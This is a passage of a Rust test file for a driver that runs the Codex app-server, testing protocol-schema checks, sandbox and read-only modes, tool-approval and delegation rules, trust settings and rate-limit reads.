/// who upgrades Codex sees what moved. What the driver does not use may
/// come and go.
#[test]
fn what_the_driver_uses_is_in_the_installed_codex_s_protocol() {
    let vars: HashMap<String, String> = std::env::vars().collect();
    let Some(codex) = find_on_path(&vars, "codex") else {
        eprintln!("no codex on the PATH: the protocol is not compared");
        return;
    };
    let schema = Schema::generate(&codex);
    let moved: Vec<String> = USES
        .iter()
        .filter_map(|(at, path, values)| schema.check(at, path, values))
        .collect();
    assert!(
        moved.is_empty(),
        "the installed Codex does not have what the driver uses:\n{}",
        moved.join("\n")
    );
    // The check itself tells a field, a value and a method that are not
    // there from those that are.
    assert!(schema
        .check("request turn/start", "noSuchField", &[])
        .is_some());
    assert!(schema
        .check(
            "notification turn/completed",
            "turn.status",
            &["noSuchStatus"]
        )
        .is_some());
    assert!(schema
        .check("notification no/such/method", "", &[])
        .is_some());
}

#[test]
fn another_thread_s_notifications_and_requests_are_not_this_session_s() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let sub = |method: &str, params: Value| {
        let mut params = params;
        params["threadId"] = json!("thread-sub");
        notification(method, params)
    };
    let reading = |driver: &mut AppServer, lines: &[Value]| -> (Vec<Event>, Vec<String>) {
        let mut out = (vec![], vec![]);
        for line in lines {
            let reading = read(driver, line.clone());
            out.0.extend(reading.events);
            out.1.extend(reading.writes);
        }
        out
    };
    let (out, writes) = reading(
        &mut driver,
        &[
            sub("turn/started", json!({"turn": {"id": "sub-1"}})),
            sub(
                "item/started",
                json!({"turnId": "sub-1", "item": {"type": "commandExecution", "id": "c-sub", "command": "ls"}}),
            ),
            sub(
                "item/agentMessage/delta",
                json!({"itemId": "m-sub", "delta": "hi"}),
            ),
            sub(
                "error",
                json!({"error": {"message": "boom"}, "willRetry": false}),
            ),
            sub(
                "turn/completed",
                json!({"turn": {"id": "sub-1", "status": "completed"}}),
            ),
            json!({"id": 40, "method": "item/commandExecution/requestApproval",
                   "params": {"threadId": "thread-sub", "turnId": "sub-1", "itemId": "c-sub", "command": "ls"}}),
        ],
    );
    assert_eq!(
        out,
        [],
        "nothing of the sub-agent's thread is this session's"
    );
    assert_eq!(
        written(&writes),
        [json!({"id": 40, "result": {"decision": "decline"}})],
        "its request is told no rather than left waiting"
    );
    // The session's own turn still runs, and is the one that ends.
    let out = events(&mut driver, &[completed("completed")]);
    assert!(
        matches!(
            out.as_slice(),
            [Event::TurnEnded {
                outcome: Outcome::Done,
                ..
            }]
        ),
        "{out:?}"
    );
}

#[test]
fn an_interrupt_for_a_turn_that_never_began_stops_no_later_one() {
    let mut driver = ready();
    // The message's turn/start fails after an interrupt asked for its turn.
    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    driver.control(&Control::Interrupt).unwrap();
    read(
        &mut driver,
        json!({"id": line["id"], "error": {"code": -32600, "message": "busy"}}),
    );
    // A turn the agent begins by itself is not interrupted for it.
    let reading = read(
        &mut driver,
        notification(
            "turn/started",
            json!({"threadId": THREAD, "turn": {"id": "turn-own"}}),
        ),
    );
    assert!(reading.writes.is_empty(), "{:?}", reading.writes);
    read(
        &mut driver,
        notification(
            "turn/completed",
            json!({"threadId": THREAD, "turn": {"id": "turn-own", "status": "completed"}}),
        ),
    );

    // A message whose turn/start is never answered, and is given up on:
    // the next message's turn is not interrupted either.
    driver.message(M1, "go", &[]).unwrap();
    driver.control(&Control::Interrupt).unwrap();
    let line: Value = serde_json::from_str(&driver.message(M2, "go", &[]).unwrap()).unwrap();
    let reading = read(
        &mut driver,
        json!({"id": line["id"], "result": {"turn": {"id": "turn-2"}}}),
    );
    assert!(reading.writes.is_empty(), "{:?}", reading.writes);
}

#[test]
fn a_change_made_while_a_turn_start_is_on_its_way_is_kept() {
    let mut driver = ready();
    let settings = |line: &str| -> Value {
        let line: Value = serde_json::from_str(line).unwrap();
        line
    };
    // Changed while the request is out: it goes with the next one.
    let line = settings(&driver.message(M1, "go", &[]).unwrap());
    assert!(line["params"].get("model").is_none());
    driver.control(&Control::SetModel("gpt-b".into())).unwrap();
    events(
        &mut driver,
        &[
            json!({"id": line["id"], "result": {"turn": {"id": "turn-1"}}}),
            completed("completed"),
        ],
    );
    let line = settings(&driver.message(M2, "go", &[]).unwrap());
    assert_eq!(line["params"]["model"], "gpt-b");
    events(
        &mut driver,
        &[
            json!({"id": line["id"], "result": {"turn": {"id": "turn-1"}}}),
            completed("completed"),
        ],
    );

    // Carried by a request that fails: it goes again with the next, unless
    // changed again since.
    driver
        .control(&Control::SetMode("full-access".into()))
        .unwrap();
    driver
        .control(&Control::SetEffort("minimal".into()))
        .unwrap();
    let line = settings(&driver.message(M1, "go", &[]).unwrap());
    assert_eq!(line["params"]["approvalPolicy"], "never");
    assert_eq!(line["params"]["effort"], "minimal");
    driver
        .control(&Control::SetMode("read-only".into()))
        .unwrap();
    read(
        &mut driver,
        json!({"id": line["id"], "error": {"code": -32600, "message": "busy"}}),
    );
    let line = settings(&driver.message(M2, "go", &[]).unwrap());
    assert_eq!(line["params"]["effort"], "minimal", "brought back");
    assert_eq!(line["params"]["sandboxPolicy"], json!({"type": "readOnly"}));
    assert_eq!(
        line["params"]["approvalPolicy"], "on-request",
        "the newer one"
    );
}

#[test]
fn a_mode_change_keeps_the_user_s_own_sandbox_settings() {
    // Started read only: the workspace settings come from the
    // configuration.
    let mut driver = fresh();
    let mut started = thread_started();
    started["sandbox"] = json!({"type": "readOnly", "networkAccess": false});
    handshake_with(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": false}),
        started,
    );
    driver.control(&Control::SetMode("auto".into())).unwrap();
    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    assert_eq!(
        line["params"]["sandboxPolicy"],
        json!({"type": "workspaceWrite", "writableRoots": ["/work/shared"], "networkAccess": true,
               "excludeTmpdirEnvVar": false, "excludeSlashTmp": false})
    );

    // Started in the workspace: Codex's own account of it is kept.
    let mut driver = fresh();
    let mut started = thread_started();
    let own = json!({"type": "workspaceWrite", "writableRoots": ["/work/demo/out"],
                     "networkAccess": true, "excludeTmpdirEnvVar": true, "excludeSlashTmp": false});
    started["sandbox"] = own.clone();
    handshake_with(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": false}),
        started,
    );
    driver
        .control(&Control::SetMode("read-only".into()))
        .unwrap();
    driver.control(&Control::SetMode("auto".into())).unwrap();
    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    assert_eq!(line["params"]["sandboxPolicy"], own);

    // Nothing known: Codex's defaults; and a name not known is read only.
    assert_eq!(
        sandbox_policy("workspace-write", None),
        json!({"type": "workspaceWrite"})
    );
    assert_eq!(
        sandbox_policy("something-new", None),
        json!({"type": "readOnly"})
    );
    assert_eq!(
        configured_workspace(&json!({"sandbox_workspace_write": null})),
        None
    );
}

#[test]
fn reading_only_holds_each_turn_to_a_read_only_sandbox_and_lets_it_go() {
    let mut driver = ready();
    let send = |driver: &mut AppServer, message: &str| -> Value {
        let line: Value =
            serde_json::from_str(&driver.message(message, "go", &[]).unwrap()).unwrap();
        events(
            driver,
            &[
                json!({"id": line["id"], "result": {"turn": {"id": "turn-1"}}}),
                completed("completed"),
            ],
        );
        line
    };
    let out = driver.control(&Control::SetReadsOnly(true)).unwrap();
    assert!(
        matches!(out, Sending::Local { ref events, .. } if events == &[Event::ReadsOnly { on: true }])
    );
    let line = send(&mut driver, M1);
    assert_eq!(line["params"]["sandboxPolicy"], json!({"type": "readOnly"}));
    assert!(line["params"].get("approvalPolicy").is_none());

    // The sandbox Codex then reports is reading only's, not the mode's.
    let out = events(
        &mut driver,
        &[notification(
            "thread/settings/updated",
            json!({"threadId": THREAD, "threadSettings": {"model": "gpt-a",
                   "approvalPolicy": "on-request", "sandboxPolicy": {"type": "readOnly"}}}),
        )],
    );
    assert!(out.is_empty(), "{out:?}");

    // A change of a file is turned down without asking.
    let reading = read(
        &mut driver,
        server_request(
            20,
            "item/fileChange/requestApproval",
            json!({"threadId": THREAD, "turnId": "turn-2", "itemId": "f1"}),
        ),
    );
    assert!(
        matches!(&reading.events[..], [Event::Notice { message, .. }] if message.contains("reads only"))
    );
    let writes = written(&reading.writes);
    assert_eq!(
        writes[0],
        json!({"id": 20, "result": {"decision": "decline"}})
    );
    assert_eq!(writes[1]["method"], "turn/steer");
    let own = writes[1]["params"]["clientUserMessageId"].as_str().unwrap();
    assert!(is_own_input(own), "{own}");
    assert!(writes[1]["params"]["input"][0]["text"]
        .as_str()
        .unwrap()
        .contains("reads only"));

    // A command to run outside the sandbox is the mode's to ask about,
    // saying nothing of reading only; an ask to widen the sandbox, or a
    // server's tool, says the session reads only.
    for (at, method, params, labelled) in [
        (
            22,
            "item/commandExecution/requestApproval",
            json!({"threadId": THREAD, "turnId": "turn-2", "itemId": "c1",
                   "command": "touch x", "reason": "needs to write"}),
            false,
        ),
        (
            23,
            "mcpServer/elicitation/request",
            json!({"threadId": THREAD, "serverName": "github", "message": "Run it?",
                   "_meta": {"codex_approval_kind": "mcp_tool_call",
                             "tool_name": "create_issue", "tool_params": {}}}),
            true,
        ),
        (
            24,
            "item/permissions/requestApproval",
            json!({"threadId": THREAD, "turnId": "turn-2", "itemId": "c2", "cwd": "/work/demo",
                   "permissions": {"fileSystem": {"write": ["/tmp/out"]}}}),
            true,
        ),
    ] {
        let reading = read(&mut driver, server_request(at, method, params));
        assert!(reading.writes.is_empty(), "{method}: {:?}", reading.writes);
        assert!(
            matches!(
                reading.events.as_slice(),
                [Event::PermissionAsked { reads_only, .. }] if *reads_only == labelled
            ),
            "{method}: {:?}",
            reading.events
        );
    }

    // Off again: the next turn goes back to the sandbox the thread had.
    driver.control(&Control::SetReadsOnly(false)).unwrap();
    let line = send(&mut driver, M2);
    assert_eq!(
        line["params"]["sandboxPolicy"],
        json!({"type": "workspaceWrite", "writableRoots": [], "networkAccess": false})
    );
    let reading = read(
        &mut driver,
        server_request(
            21,
            "item/fileChange/requestApproval",
            json!({"threadId": THREAD, "turnId": "turn-2", "itemId": "f2"}),
        ),
    );
    assert!(reading.writes.is_empty());
    assert!(
        matches!(
            reading.events.as_slice(),
            [Event::PermissionAsked {
                reads_only: false,
                ..
            }]
        ),
        "{:?}",
        reading.events
    );
}

#[test]
fn reading_only_leaves_the_workbench_s_contained_tools_unlabelled() {
    let vars = HashMap::new();
    let server = PathBuf::from("/opt/workbench/chord-remote");
    let mut driver = launch_with(&vars, |launch| {
        launch.tool_server = Some(Box::leak(server.into_boxed_path()));
    });
    handshake(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": false}),
    );
    driver.control(&Control::SetReadsOnly(true)).unwrap();
    for (at, server, tool, labelled) in [
        (30, "chord", "sessions", false),
        (31, "chord", "notes", false),
        (32, "chord", "note", false),
        (33, "chord", "start", true),
        (34, "chord", "browser_snapshot", true),
        (35, "other", "notes", true),
    ] {
        assert_eq!(
            elicited(&mut driver, at, server, tool),
            labelled,
            "{server} {tool}"
        );
    }
}

/// A plugin's tool the plugin said only reads runs without asking on the
/// workbench's server, reading only or not; one that said nothing, and a
/// tool of the same name on another server, are asked.
#[test]
fn a_plugin_s_tool_that_only_reads_runs_unasked() {
    let home = crate::scratch::Scratch::new("codex-plugin-reads");
    let path = crate::plugins::tools_path(&home);
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    let tool = |name: &str, read_only: bool| {
        json!({
            "name": format!("github_{name}"),
            "description": "",
            "inputSchema": { "type": "object", "properties": {} },
            "source": "chord-plugins-1",
            "plugin": "github",
            "tool": name,
            "readOnly": read_only,
        })
    };
    std::fs::write(
        &path,
        json!([tool("watch", true), tool("merge", false)]).to_string(),
    )
    .unwrap();
    let server: &'static Path = Box::leak(PathBuf::from("/opt/workbench/chord-remote").into());
    let at: &'static Path = Box::leak(home.to_path_buf().into());
    let vars = HashMap::new();
    let mut driver = launch_with(&vars, |launch| {
        launch.tool_server = Some(server);
        launch.home = Some(at);
    });
    handshake(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": false}),
    );
    for (n, reads_only) in [(40, false), (50, true)] {
        driver.control(&Control::SetReadsOnly(reads_only)).unwrap();
        let reading = read(
            &mut driver,
            server_request(
                n,
                "mcpServer/elicitation/request",
                json!({"threadId": THREAD, "serverName": "chord", "message": "Run it?",
                       "_meta": {"codex_approval_kind": "mcp_tool_call",
                                 "tool_name": "github_watch", "tool_params": {}}}),
            ),
        );
        assert!(reading.events.is_empty(), "{:?}", reading.events);
        let answer: Value = serde_json::from_str(&reading.writes[0]).unwrap();
        assert_eq!(
            answer,
            json!({"id": n, "result": {"action": "accept", "content": null}})
        );
        assert!(elicited(&mut driver, n + 1, "chord", "github_merge") == reads_only);
        assert!(elicited(&mut driver, n + 2, "other", "github_watch") == reads_only);
    }
}

#[test]
fn reading_only_labels_a_server_named_chord_that_the_workbench_did_not_attach() {
    let mut driver = launch_with(&HashMap::new(), |_| {});
    handshake(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": false}),
    );
    driver.control(&Control::SetReadsOnly(true)).unwrap();
    for (at, tool) in [(30, "notes"), (31, "sessions")] {
        assert!(elicited(&mut driver, at, "chord", tool), "{tool}");
    }
}

/// Whether the ask a server's tool call raises says the session reads only.
fn elicited(driver: &mut AppServer, at: i64, server: &str, tool: &str) -> bool {
    let reading = read(
        driver,
        server_request(
            at,
            "mcpServer/elicitation/request",
            json!({"threadId": THREAD, "serverName": server, "message": "Run it?",
                   "_meta": {"codex_approval_kind": "mcp_tool_call",
                             "tool_name": tool, "tool_params": {}}}),
        ),
    );
    match reading.events.as_slice() {
        [Event::PermissionAsked { reads_only, .. }] => *reads_only,
        other => panic!("{server} {tool}: {other:?}"),
    }
}

const MEMBER: &str = "5e55a0de-0000-4000-8000-000000000001";

/// A session with the workbench's server attached, known as `token` to the
/// workbench at `home`, whose `config/read` is answered as `configured`.
fn in_a_run(home: &Path, token: &str, configured: Value) -> AppServer {
    let vars: &'static HashMap<String, String> = Box::leak(Box::default());
    let server: &'static Path = Box::leak(PathBuf::from("/opt/workbench/chord-remote").into());
    let home: &'static Path = Box::leak(home.to_path_buf().into());
    let token: &'static str = Box::leak(token.to_string().into_boxed_str());
    let mut driver = launch_with(vars, |launch| {
        launch.tool_server = Some(server);
        launch.home = Some(home);
        launch.token = Some(token);
    });
    handshake_configured(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": false}),
        thread_started(),
        configured,
    );
    driver
}

/// A run led by "lead", whose reviewer "rev" is the session [`MEMBER`].
fn a_run(label: &str) -> (crate::scratch::Scratch, crate::scratch::Scratch) {
    let (home, folder) = crate::run::tests::started(label, crate::team::QUICK_FIX, &[]);
    crate::run::join(
        &home,
        "lead",
        "rev",
        "Reviewer",
        &folder,
        Some(MEMBER),
        true,
        "brief",
    )
    .unwrap();
    (home, folder)
}

/// What a call of `server`'s `tool` naming `session` comes to: "" where
/// the driver answers it yes without asking, "ask" where the user is
/// asked, and "ask reading only" where the ask carries that label.
fn lead_called(
    driver: &mut AppServer,
    at: i64,
    server: &str,
    tool: &str,
    session: Option<&str>,
) -> &'static str {
    let mut params = json!({});
    if let Some(session) = session {
        params["session"] = json!(session);
    }
    lead_called_with(driver, at, server, tool, params)
}

/// [`lead_called`], with the tool's arguments as given.
fn lead_called_with(
    driver: &mut AppServer,
    at: i64,
    server: &str,
    tool: &str,
    params: Value,
) -> &'static str {
    let reading = read(
        driver,
        server_request(
            at,
            "mcpServer/elicitation/request",
            json!({"threadId": THREAD, "serverName": server, "message": "Run it?",
                   "_meta": {"codex_approval_kind": "mcp_tool_call",
                             "tool_name": tool, "tool_params": params}}),
        ),
    );
    match (
        written(&reading.writes).as_slice(),
        reading.events.as_slice(),
    ) {
        ([answer], []) => {
            assert_eq!(
                *answer,
                json!({"id": at, "result": {"action": "accept", "content": null}})
            );
            ""
        }
        ([], [Event::PermissionAsked { reads_only, .. }]) => {
            if *reads_only {
                "ask reading only"
            } else {
                "ask"
            }
        }
        other => panic!("{server} {tool}: {other:?}"),
    }
}

#[test]
fn a_codex_lead_starts_writes_to_and_stops_its_members_unasked() {
    let (home, _folder) = a_run("codex-lead-delegates");
    for reads_only in [false, true] {
        let mut lead = in_a_run(&home, "lead", json!({"result": config()}));
        lead.control(&Control::SetReadsOnly(reads_only)).unwrap();
        assert_eq!(lead_called(&mut lead, 1, "chord", "start", None), "");
        for tool in ["send", "stop"] {
            assert_eq!(
                lead_called(&mut lead, 2, "chord", tool, Some(MEMBER)),
                "",
                "{tool}"
            );
            assert_eq!(
                lead_called(&mut lead, 3, "chord", tool, Some("5e55a0de")),
                "",
                "{tool} by the start of its id"
            );
        }
        // Another server's tool of the same name, the workbench's other
        // tools, and a name that is only like a lead's, ask as the mode
        // says.
        assert!(lead_called(&mut lead, 4, "other", "start", None).starts_with("ask"));
        assert!(lead_called(&mut lead, 5, "chord", "terminal", None).starts_with("ask"));
        for tool in ["Start", "STOP", "chord_start", "start_", "sen"] {
            assert!(
                lead_called(&mut lead, 6, "chord", tool, Some(MEMBER)).starts_with("ask"),
                "{tool}"
            );
        }
    }
}

#[test]
fn a_codex_lead_writes_unasked_to_a_member_that_went_on_under_a_new_id() {
    let (home, _folder) = a_run("codex-lead-went-on");
    let fresh = "9e990c1d-0000-4000-8000-000000000002";
    crate::run::went_on(&home, "rev", fresh).unwrap();
    let mut lead = in_a_run(&home, "lead", json!({"result": config()}));
    lead.control(&Control::SetReadsOnly(true)).unwrap();
    for tool in ["send", "stop"] {
        for session in [fresh, MEMBER, &fresh[..8], &MEMBER[..8]] {
            assert_eq!(
                lead_called(&mut lead, 1, "chord", tool, Some(session)),
                "",
                "{tool} {session}"
            );
        }
        for session in ["9e990c1", "0badc0de-0000-4000-8000-000000000003"] {
            assert_eq!(
                lead_called(&mut lead, 2, "chord", tool, Some(session)),
                "ask reading only",
                "{tool} {session}"
            );
        }
    }
}

#[test]
fn a_codex_lead_s_subagent_is_turned_down_before_it_delegates() {
    let (home, _folder) = a_run("codex-lead-subagent");
    let mut lead = in_a_run(&home, "lead", json!({"result": config()}));
    // A subagent asks on a thread of its own, which is not this session's.
    for (at, tool, session) in [(1, "start", None), (2, "send", Some(MEMBER))] {
        let mut params = json!({});
        if let Some(session) = session {
            params["session"] = json!(session);
        }
        let reading = read(
            &mut lead,
            server_request(
                at,
                "mcpServer/elicitation/request",
                json!({"threadId": "thread-sub", "serverName": "chord", "message": "Run it?",
                       "_meta": {"codex_approval_kind": "mcp_tool_call",
                                 "tool_name": tool, "tool_params": params}}),
            ),
        );
        assert_eq!(reading.events, [], "{tool}");
        assert_eq!(
            written(&reading.writes),
            [json!({"id": at, "result": {"action": "decline", "content": null}})],
            "{tool}"
        );
    }
    // One of its own subagents asks the user, as delegating is not taken
    // for the lead's.
    turn(&mut lead, M1);
    read(
        &mut lead,
        spawn(
            "item/completed",
            "sp",
            json!({"thread-sub": {"status": "running"}}),
        ),
    );
    let reading = read(
        &mut lead,
        server_request(
            3,
            "mcpServer/elicitation/request",
            json!({"threadId": "thread-sub", "serverName": "chord", "message": "Run it?",
                   "_meta": {"codex_approval_kind": "mcp_tool_call",
                             "tool_name": "start", "tool_params": {}}}),
        ),
    );
    assert!(reading.writes.is_empty(), "{:?}", reading.writes);
    assert!(
        matches!(&reading.events[..], [Event::PermissionAsked { parent: Some(parent), .. }] if parent == "sp"),
        "{:?}",
        reading.events
    );
}

#[test]
fn a_codex_lead_is_asked_before_a_send_or_a_stop_to_a_session_outside_its_run() {
    let (home, _folder) = a_run("codex-lead-outside");
    let mut lead = in_a_run(&home, "lead", json!({"result": config()}));
    for tool in ["send", "stop"] {
        // Named by no one, by too little of an id, or by an id no member
        // of the run has.
        for session in [
            None,
            Some(""),
            Some("5e55a0d"),
            Some("0badc0de-0000-4000-8000-000000000002"),
        ] {
            assert_eq!(
                lead_called(&mut lead, 1, "chord", tool, session),
                "ask",
                "{tool} {session:?}"
            );
        }
    }
    // A session named by anything but a string.
    for session in [
        json!(5),
        json!(null),
        json!([MEMBER]),
        json!({"id": MEMBER}),
    ] {
        assert_eq!(
            lead_called_with(&mut lead, 1, "chord", "send", json!({ "session": session })),
            "ask",
            "{session}"
        );
    }
    // Reading only, the ask keeps the label it has for any other tool.
    lead.control(&Control::SetReadsOnly(true)).unwrap();
    assert_eq!(
        lead_called(&mut lead, 2, "chord", "stop", Some("0badc0de")),
        "ask reading only"
    );
}

#[test]
fn a_codex_session_that_leads_no_run_is_asked_before_it_delegates() {
    let (home, _folder) = a_run("codex-not-a-lead");
    let calls: [(&str, Option<&str>); 3] = [
        ("start", None),
        ("send", Some(MEMBER)),
        ("stop", Some(MEMBER)),
    ];
    // A member of the run, a session in no run, and a lead whose server
    // the workbench did not attach.
    let mut member = in_a_run(&home, "rev", json!({"result": config()}));
    let mut outside = in_a_run(&home, "solo", json!({"result": config()}));
    let home_path: &'static Path = Box::leak(home.to_path_buf().into());
    let mut unattached = launch_with(Box::leak(Box::default()), |launch| {
        launch.home = Some(home_path);
        launch.token = Some("lead");
    });
    handshake(
        &mut unattached,
        json!({"account": null, "requiresOpenaiAuth": false}),
    );
    for (tool, session) in calls {
        for (who, driver) in [
            ("member", &mut member),
            ("outside", &mut outside),
            ("unattached", &mut unattached),
        ] {
            assert_eq!(
                lead_called(driver, 1, "chord", tool, session),
                "ask",
                "{who} {tool}"
            );
        }
    }

    // With agents off the run holds nothing, and once it ends the session
    // leads none: both are read at each call.
    let mut lead = in_a_run(&home, "lead", json!({"result": config()}));
    crate::run::tests::agents_switched(&home, false);
    for (tool, session) in calls {
        assert_eq!(
            lead_called(&mut lead, 2, "chord", tool, session),
            "ask",
            "agents off {tool}"
        );
    }
    crate::run::tests::agents_switched(&home, true);
    assert_eq!(lead_called(&mut lead, 3, "chord", "start", None), "");
    crate::run::end(&home, "lead").unwrap();
    for (tool, session) in calls {
        assert_eq!(
            lead_called(&mut lead, 4, "chord", tool, session),
            "ask",
            "ended {tool}"
        );
    }
}

#[test]
fn a_codex_lead_is_asked_where_the_user_set_an_approval_for_the_tool() {
    let (home, _folder) = a_run("codex-lead-theirs");
    let configured = |server: Value| {
        let mut answer = json!({"result": config()});
        answer["result"]["config"]["mcp_servers"] = json!({ "chord": server });
        answer
    };
    // An approval of the tool's own holds for that tool only.
    let mut lead = in_a_run(
        &home,
        "lead",
        configured(json!({"tools": {"start": {"approval_mode": "prompt"}}})),
    );
    assert_eq!(lead_called(&mut lead, 1, "chord", "start", None), "ask");
    assert_eq!(lead_called(&mut lead, 2, "chord", "send", Some(MEMBER)), "");
    // One for the whole server holds for every tool.
    let mut lead = in_a_run(
        &home,
        "lead",
        configured(json!({"default_tools_approval_mode": "prompt"})),
    );
    assert_eq!(lead_called(&mut lead, 1, "chord", "start", None), "ask");
    assert_eq!(
        lead_called(&mut lead, 2, "chord", "stop", Some(MEMBER)),
        "ask"
    );
    // Where the configuration could not be read, or came without its
    // object, what the user set is not known.
    for configured in [
        json!({"error": {"code": -32603, "message": "no"}}),
        json!({"result": {"origins": {}}}),
        json!({"result": {"config": null}}),
    ] {
        let mut lead = in_a_run(&home, "lead", configured.clone());
        assert_eq!(
            lead_called(&mut lead, 1, "chord", "start", None),
            "ask",
            "{configured}"
        );
        assert_eq!(
            lead_called(&mut lead, 2, "chord", "send", Some(MEMBER)),
            "ask",
            "{configured}"
        );
    }
}

#[test]
fn a_session_started_reading_only_holds_its_first_turn_to_it() {
    let mut driver = launch_with(&HashMap::new(), |launch| launch.reads_only = true);
    handshake(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": false}),
    );
    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    assert_eq!(line["params"]["sandboxPolicy"], json!({"type": "readOnly"}));
}

#[test]
fn a_request_too_long_to_read_is_told_no() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let refused = |driver: &mut AppServer, head: &str| -> Vec<Value> {
        driver.skipping(head.as_bytes());
        driver.skipping(&[b'x'; 10_000]);
        written(&driver.skipped().writes)
    };
    assert_eq!(
        refused(
            &mut driver,
            r#"{"id":7,"method":"mcpServer/elicitation/request","params":{"threadId":"thread-1","_meta":{"tool_params":{"text":"xxx"#,
        ),
        [json!({"id": 7, "result": {"action": "decline", "content": null}})]
    );
    assert_eq!(
        refused(
            &mut driver,
            r#"{"method": "item/permissions/requestApproval", "id": "s-2", "params": {"permissions": {"x": "xx"#,
        ),
        [json!({"id": "s-2", "result": {"permissions": {}, "scope": "turn"}})]
    );
    assert_eq!(
        refused(
            &mut driver,
            r#"{"id":8,"method":"item/tool/call","params":{"arguments":"xx"#
        ),
        [json!({"id": 8, "error": {"code": -32601, "message": "not handled by Chord"}})]
    );
    // An id inside the params is not the request's.
    assert_eq!(
        refused(
            &mut driver,
            r#"{"method":"item/commandExecution/requestApproval","params":{"id":3,"command":"xx"#
        ),
        Vec::<Value>::new()
    );
}

#[test]
fn an_mcp_approval_names_its_own_call_or_none() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let call = |id: &str, tool: &str, arguments: Value| {
        item(
            "item/started",
            json!({"type": "mcpToolCall", "id": id, "server": "docs", "tool": tool,
                   "arguments": arguments, "status": "inProgress"}),
        )
    };
    events(
        &mut driver,
        &[
            call("call_a", "search", json!({"q": "a"})),
            call("call_b", "search", json!({"q": "b"})),
            call("call_c", "fetch", json!({"url": "x"})),
        ],
    );
    let asked = |driver: &mut AppServer, id: i64, tool: &str, params: Value| -> Option<String> {
        let out = events(
            driver,
            &[server_request(
                id,
                "mcpServer/elicitation/request",
                json!({"threadId": THREAD, "turnId": "turn-1", "serverName": "docs", "mode": "form",
                       "message": "?", "requestedSchema": {"type": "object", "properties": {}},
                       "_meta": {"codex_approval_kind": "mcp_tool_call", "tool_name": tool,
                                 "tool_params": params}}),
            )],
        );
        match &out[..] {
            [Event::PermissionAsked { call, .. }] => call.clone(),
            other => panic!("{other:?}"),
        }
    };
    assert_eq!(
        asked(&mut driver, 1, "fetch", json!({"url": "x"})).as_deref(),
        Some("call_c"),
        "the one call of that tool"
    );
    assert_eq!(
        asked(&mut driver, 2, "search", json!({"q": "b"})).as_deref(),
        Some("call_b"),
        "of two, the one with these arguments"
    );
    assert_eq!(
        asked(&mut driver, 3, "search", json!({"q": "z"})),
        None,
        "nothing tells them apart"
    );
}

#[test]
fn trust_is_read_and_written_in_the_home_the_codex_process_runs_with() {
    let base = crate::scratch::Scratch::new("codex-trust-home");
    let home = base.join("home");
    let shell = base.join("shell-codex");
    let folder = base.join("work");
    std::fs::create_dir_all(home.join(".codex")).unwrap();
    std::fs::create_dir_all(&shell).unwrap();
    std::fs::create_dir_all(&folder).unwrap();
    let key = dunce::canonicalize(&folder).unwrap();
    let trusting = format!(
        "[projects.'{}']\ntrust_level = \"trusted\"\n",
        key.to_string_lossy()
    );
    // The home the user's own folder holds trusts the folder; the one the
    // launch environment names does not.
    std::fs::write(home.join(".codex").join("config.toml"), &trusting).unwrap();
    let named =
        |dir: &Path| HashMap::from([("CODEX_HOME".to_string(), dir.to_string_lossy().to_string())]);
    let env = named(&shell);
    assert!(!CODEX_APP_SERVER.trusted(&home, None, &env, &folder));
    CODEX_APP_SERVER.trust(&home, None, &env, &folder).unwrap();
    assert!(std::fs::read_to_string(shell.join("config.toml"))
        .unwrap()
        .contains("trusted"));
    assert!(CODEX_APP_SERVER.trusted(&home, None, &env, &folder));

    // With no CODEX_HOME, or an empty one, the user's `.codex`.
    assert!(CODEX_APP_SERVER.trusted(&home, None, &HashMap::new(), &folder));
    let empty = HashMap::from([("CODEX_HOME".to_string(), String::new())]);
    assert!(CODEX_APP_SERVER.trusted(&home, None, &empty, &folder));

    // A relative one is no home at all: the user's `.codex` stands.
    let relative = named(Path::new("relative-codex"));
    assert!(CODEX_APP_SERVER.trusted(&home, None, &relative, &folder));

    // An account's home wins over the environment.
    let account = base.join("account");
    std::fs::create_dir_all(&account).unwrap();
    assert!(!CODEX_APP_SERVER.trusted(&home, Some(&account), &HashMap::new(), &folder));
}

/// The reads of the limits among lines written.
fn limit_reads(lines: &[String]) -> Vec<Value> {
    written(lines)
        .into_iter()
        .filter(|line| line["method"] == "account/rateLimits/read")
        .inspect(|line| assert_eq!(line["params"], json!({"excludeResetCreditDetails": true})))
        .collect()
}

/// A driver that is ready, and the id of the read of the limits it asked
/// for then.
fn ready_reading() -> (AppServer, Value) {
    let mut driver = fresh();
    let (lines, _) = handshake(
        &mut driver,
        json!({"account": {"type": "chatgpt", "email": null, "planType": "plus"},
               "requiresOpenaiAuth": true}),
    );
    let reads: Vec<&Value> = lines
        .iter()
        .filter(|line| line["method"] == "account/rateLimits/read")
        .collect();
    assert_eq!(reads.len(), 1, "read once ready: {lines:?}");
    assert_eq!(
        reads[0]["params"],
        json!({"excludeResetCreditDetails": true})
    );
    (driver, reads[0]["id"].clone())
}

/// Makes the last read asked as old as a read stands for. A clock that
/// cannot go back that far forgets the read, which is older still.
fn aged(driver: &mut AppServer) {
    driver.rate_limits_asked = driver
        .rate_limits_asked
        .and_then(|asked| asked.checked_sub(crate::integrated::LIMITS_AGE));
}

/// A turn of a message, from its start to its end.
fn turn_through(driver: &mut AppServer, message: &str) -> Reading {
    turn(driver, message);
    read(driver, completed("completed"))
}

/// A snapshot of the limits, in the shape Codex 0.169.0 answers a read
/// with one.
fn rate_limits(session: i64, week: i64) -> Value {
    json!({"limitId": "codex", "limitName": null, "normalModelSlug": null,
           "primary": {"usedPercent": session, "windowDurationMins": 300, "resetsAt": 1_900_000_000},
           "secondary": {"usedPercent": week, "windowDurationMins": 10_080, "resetsAt": 1_900_500_000},
           "credits": {"hasCredits": false, "unlimited": false, "balance": null},
